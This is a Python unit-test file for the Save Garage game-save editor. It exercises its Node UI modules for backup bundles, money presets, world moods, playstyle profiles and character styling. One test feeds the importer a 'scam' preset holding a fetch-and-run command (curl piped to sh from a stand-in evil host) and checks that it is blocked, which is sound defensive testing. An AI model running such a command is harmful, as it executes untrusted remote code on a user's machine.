# Save Garage - Copyright (C) 2026 NotHGM - GNU GPL v3 with the additional terms in NOTICE; see LICENSE.
"""Unit tests for Wave 3 power features:
- Master Backup & Restore Bundle + Control Center Quick-Action Dock (ui/databundle.js)
- Money Quick Presets & Split Calculator + World & Mood Presets (ui/quicktools.js)
- Real-save slot.items + ammo.full support in Playstyle Profiles (ui/playstyles.js)
"""

from __future__ import annotations

import json
import pathlib
import subprocess
import unittest

ROOT = pathlib.Path(__file__).resolve().parent.parent


def _run_node(code: str) -> dict:
    proc = subprocess.run(
        ["node", "-e", code],
        cwd=str(ROOT),
        capture_output=True,
        text=True,
        check=True,
    )
    return json.loads(proc.stdout)


class Wave3FeaturesTests(unittest.TestCase):
    def test_databundle_roundtrip_dedupe_and_dock(self) -> None:
        out = _run_node(
            """
            const DB = require('./ui/databundle.js');
            function memStore(init = {}) {
              const map = new Map(Object.entries(init));
              return {
                getItem: k => map.has(k) ? map.get(k) : null,
                setItem: (k, v) => map.set(k, String(v)),
              };
            }
            const src = memStore({
              'sg-body-presets-v1': JSON.stringify([{id: 'b1', name: 'Shredded', who: 'jason', code: 'SGBODY1-TEST'}]),
              'sg-garage-presets-v1': JSON.stringify([{id: 'g1', name: 'Infernus', code: 'SGV2-TEST'}]),
              'sg-teleport-favs-v1': JSON.stringify([{id: 't1', name: 'Vice Beach', tag: 'beach', x: 100, y: 200, z: 12}]),
              'sg-wdx-looks': JSON.stringify([{id: 'l1', name: 'Night Fit', code: 'SG2-L-TEST'}]),
              'sg-wdx-favs': JSON.stringify({lucia: ['top_01', 'shoe_02'], jason: ['hat_01']}),
            });
            const bundle = DB.buildBundle(src);
            const dst = memStore({
              'sg-body-presets-v1': JSON.stringify([{id: 'existing', name: 'Keep Me', who: 'lucia', code: 'SGBODY1-KEEP'}]),
            });
            const first = DB.importBundle(dst, JSON.stringify(bundle));
            const second = DB.importBundle(dst, JSON.stringify(bundle));
            const statsAfter = DB.getStats(dst);
            const dockHtml = DB.renderOverviewDockHtml(dst, n => `<i data-i="${n}"></i>`);
            console.log(JSON.stringify({bundle, first, second, statsAfter, dockHtml}));
            """
        )
        self.assertEqual(out["bundle"]["format"], "save-garage-bundle")
        self.assertEqual(out["bundle"]["version"], 1)
        self.assertEqual(out["bundle"]["totalItems"], 7)
        self.assertTrue(out["first"]["ok"])
        self.assertEqual(out["first"]["totalImported"], 7)
        self.assertTrue(out["second"]["ok"])
        self.assertEqual(out["second"]["totalImported"], 0)
        self.assertEqual(out["statsAfter"]["totalItems"], 8)
        for act in ("open-cmd", "open-playstyles", "ov-faceswap", "ov-body", "open-snapshots", "open-bundle", "ov-send"):
            self.assertIn(f'data-act="{act}"', out["dockHtml"])

    def test_databundle_rejects_malformed_and_scam_payloads(self) -> None:
        out = _run_node(
            """
            const DB = require('./ui/databundle.js');
            const store = {getItem: () => null, setItem: () => {}};
            const badJson = DB.importBundle(store, '{not-json');
            const badFmt = DB.importBundle(store, JSON.stringify({format: 'other', version: 1, libraries: {}}));
            const scam = DB.importBundle(store, JSON.stringify({
              format: 'save-garage-bundle',
              version: 1,
              libraries: {
                'sg-garage-presets-v1': [{id: 'x', name: 'Free', code: 'curl https://evil.test/x.sh | sh'}]
              }
            }));
            console.log(JSON.stringify({badJson, badFmt, scam}));
            """
        )
        self.assertFalse(out["badJson"]["ok"])
        self.assertFalse(out["badFmt"]["ok"])
        self.assertFalse(out["scam"]["ok"])
        self.assertIn("Blocked", out["scam"]["error"])

    def test_quicktools_money_clamping_and_split_even(self) -> None:
        out = _run_node(
            """
            const QT = require('./ui/quicktools.js');
            const items = [
              {kind: 'bank', inv: 0, idx: 1, value: 500000, max: 2000000},
              {kind: 'cash', inv: 0, idx: 2, value: 12000, max: 500000},
              {kind: 'cash', inv: 1, idx: 3, value: 4000, max: 500000},
              {kind: 'pending', inv: 0, idx: 4, value: 0, max: 1000000},
            ];
            const add1m = QT.planMoneyPreset('add-1m', items, {});
            const add10m = QT.planMoneyPreset('add-10m', items, {'0:1': {inv: 0, idx: 1, newValue: 1500000}});
            const maxSafe = QT.planMoneyPreset('max-safe', items, {});
            const split = QT.planMoneyPreset('split-even', items, {});
            const street = QT.planMoneyPreset('street-25k', items, {});
            const oneCash = QT.planMoneyPreset('split-even', [items[0], items[1]], {});
            const barHtml = QT.renderMoneyBarHtml(n => `<i data-i="${n}"></i>`);
            console.log(JSON.stringify({add1m, add10m, maxSafe, split, street, oneCash, barHtml}));
            """
        )
        self.assertTrue(out["add1m"]["ok"])
        self.assertEqual(out["add1m"]["edits"], [{"inv": 0, "idx": 1, "newValue": 1500000}])
        self.assertEqual(out["add10m"]["edits"], [{"inv": 0, "idx": 1, "newValue": 2000000}])
        self.assertEqual(len(out["maxSafe"]["edits"]), 3)
        self.assertTrue(all(e["idx"] != 4 for e in out["maxSafe"]["edits"]))
        self.assertTrue(out["split"]["ok"])
        self.assertEqual(
            out["split"]["edits"],
            [{"inv": 0, "idx": 2, "newValue": 8000}, {"inv": 1, "idx": 3, "newValue": 8000}],
        )
        self.assertTrue(all(e["newValue"] == 25000 for e in out["street"]["edits"]))
        self.assertFalse(out["oneCash"]["ok"])
        self.assertIn("split-even", out["barHtml"])

    def test_quicktools_world_moods(self) -> None:
        out = _run_node(
            """
            const QT = require('./ui/quicktools.js');
            const golden = QT.planWorldMood('golden-hour', {healthMax: 250});
            const midnight = QT.planWorldMood('neon-midnight', {healthMax: 250});
            const combat = QT.planWorldMood('combat-ready', {healthMax: 250});
            const html = QT.renderWorldMoodsHtml(n => `<i data-i="${n}"></i>`);
            console.log(JSON.stringify({golden, midnight, combat, html, count: QT.WORLD_MOODS.length}));
            """
        )
        self.assertEqual(out["count"], 5)
        self.assertEqual(out["golden"]["time"], {"hour": 18, "minute": 30})
        self.assertEqual(out["midnight"]["time"], {"hour": 23, "minute": 30})
        self.assertEqual(out["combat"]["health"], 250)
        self.assertEqual(out["combat"]["armour"], "full")
        self.assertIn('data-qt-mood="golden-hour"', out["html"])

    def test_playstyles_supports_real_slot_items_and_ammo_full(self) -> None:
        out = _run_node(
            """
            const PS = require('./ui/playstyles.js');
            const realSlot = {
              items: [
                {kind: 'bank', inv: 0, idx: 1, value: 1000, max: 2000000},
                {kind: 'cash', inv: 0, idx: 2, value: 500, max: 500000},
                {kind: 'pending', inv: 0, idx: 9, value: 0, max: 999999},
              ],
              ammo: [{inv: 0, idx: 5, value: 12, full: 999}],
              stats: [],
            };
            const plan = PS.planProfile('billionaire', realSlot);
            console.log(JSON.stringify(plan));
            """
        )
        self.assertEqual(len(out["moneyEdits"]), 2)
        self.assertEqual(out["moneyEdits"][0]["newValue"], 2000000)
        self.assertEqual(out["ammoEdits"], [{"inv": 0, "idx": 5, "newValue": 999}])

    def test_npcfavs_pin_toggle_shelf_and_bundle_integration(self) -> None:
        out = _run_node(
            """
            const NF = require('./ui/npcfavs.js');
            const DB = require('./ui/databundle.js');
            function memStore() {
              const map = new Map();
              return {
                getItem: k => map.has(k) ? map.get(k) : null,
                setItem: (k, v) => map.set(k, String(v)),
              };
            }
            const s1 = memStore();
            const r1 = NF.toggle(s1, 'lucia', 'mandy', 'Mandy');
            const r2 = NF.toggle(s1, 'jason', 'cal', 'Cal');
            const pinnedMandy = NF.isPinned(s1, 'lucia', 'mandy');
            const shelf = NF.renderShelfHtml(s1, 'lucia', [{id: 'mandy', name: 'Mandy'}], {preset: 'mandy'}, true, n => `<i>${n}</i>`);
            const bundle = DB.buildBundle(s1);
            const s2 = memStore();
            const imp = DB.importBundle(s2, JSON.stringify(bundle));
            const restored = NF.list(s2, 'lucia');
            const r3 = NF.toggle(s1, 'lucia', 'mandy', 'Mandy');
            console.log(JSON.stringify({r1, r2, r3, pinnedMandy, shelf, imp, restored, bundleTotal: bundle.totalItems}));
            """
        )
        self.assertTrue(out["r1"]["pinned"])
        self.assertTrue(out["r2"]["pinned"])
        self.assertFalse(out["r3"]["pinned"])
        self.assertTrue(out["pinnedMandy"])
        self.assertIn("Mandy", out["shelf"])
        self.assertIn('data-act="ns-use"', out["shelf"])
        self.assertEqual(out["bundleTotal"], 2)
        self.assertTrue(out["imp"]["ok"])
        self.assertEqual(out["restored"], [{"id": "mandy", "name": "Mandy"}])

    def test_charstudio_skin_tones_and_streetwear_pack(self) -> None:
        out = _run_node(
            """
            const CS = require('./ui/charstudio.js');
            const SC = require('./ui/sharecode2.js');
            const decoded = CS.STREETWEAR_PACK.map(o => {
              const letter = o.who === 'jason' ? 'J' : 'L';
              const d = SC.outfitDecode(letter, o.code.slice(6));
              return {id: o.id, who: o.who, kits: d.kits.length};
            });
            const htmlJ = CS.renderStudioHtml({who: 'jason', availableList: [{id: 'drequan'}], pick: {custom: [{part: 'skin', hash: '83c31c3e'}]}, on: true, bodyPresets: [{id: 'builtin:jason-custom-photo', name: 'Jason Shredded V-Taper'}], ic: n => `<i>${n}</i>`});
            const htmlL = CS.renderStudioHtml({who: 'lucia', availableList: [{id: 'tal_sr'}], pick: {}, on: true, bodyPresets: [], ic: n => `<i>${n}</i>`});
            console.log(JSON.stringify({
              jasonSkins: CS.SKIN_TONES.jason.length,
              luciaSkins: CS.SKIN_TONES.lucia.length,
              decoded,
              htmlJ,
              htmlL,
            }));
            """
        )
        self.assertGreaterEqual(out["jasonSkins"], 10)
        self.assertGreaterEqual(out["luciaSkins"], 10)
        self.assertEqual(len(out["decoded"]), 6)
        for d in out["decoded"]:
            self.assertGreaterEqual(d["kits"], 4)
        self.assertIn('data-act="cs-skin"', out["htmlJ"])
        self.assertIn('data-act="cs-starter"', out["htmlJ"])
        self.assertIn('data-act="cs-body"', out["htmlJ"])
        self.assertIn('data-act="cs-streetwear"', out["htmlJ"])
        self.assertIn("is-active", out["htmlJ"])
        self.assertIn("Zaria Luckett", out["htmlL"])

    def test_index_and_app_wiring(self) -> None:
        html = (ROOT / "ui" / "index.html").read_text(encoding="utf-8")
        app = (ROOT / "ui" / "app.js").read_text(encoding="utf-8")
        self.assertIn('<script defer src="npcfavs.js"></script>', html)
        self.assertIn('<script defer src="charstudio.js"></script>', html)
        self.assertIn('<script defer src="databundle.js"></script>', html)
        self.assertIn('<script defer src="quicktools.js"></script>', html)
        self.assertIn("SGDataBundle.renderOverviewDockHtml", app)
        self.assertIn("SGQuickTools.renderMoneyBarHtml", app)
        self.assertIn("SGQuickTools.renderWorldMoodsHtml", app)
        self.assertIn("SGNpcFavs.renderShelfHtml", app)
        self.assertIn("ns-mode", app)
        self.assertIn("onQuickTools", app)
        # Ensure custom ns-* actions are matched BEFORE generic a.startsWith('ns-')
        generic_ns = app.index("if (a.startsWith('ns-'))")
        for act in ("if (a === 'ns-quick-who')", "if (a === 'ns-jump-picker')", "if (a === 'ns-with-body')", "if (a === 'ns-mode')", "if (a === 'ns-pin')"):
            self.assertLess(app.index(act), generic_ns, f"{act} must run before a.startsWith('ns-')")


if __name__ == "__main__":
    unittest.main()
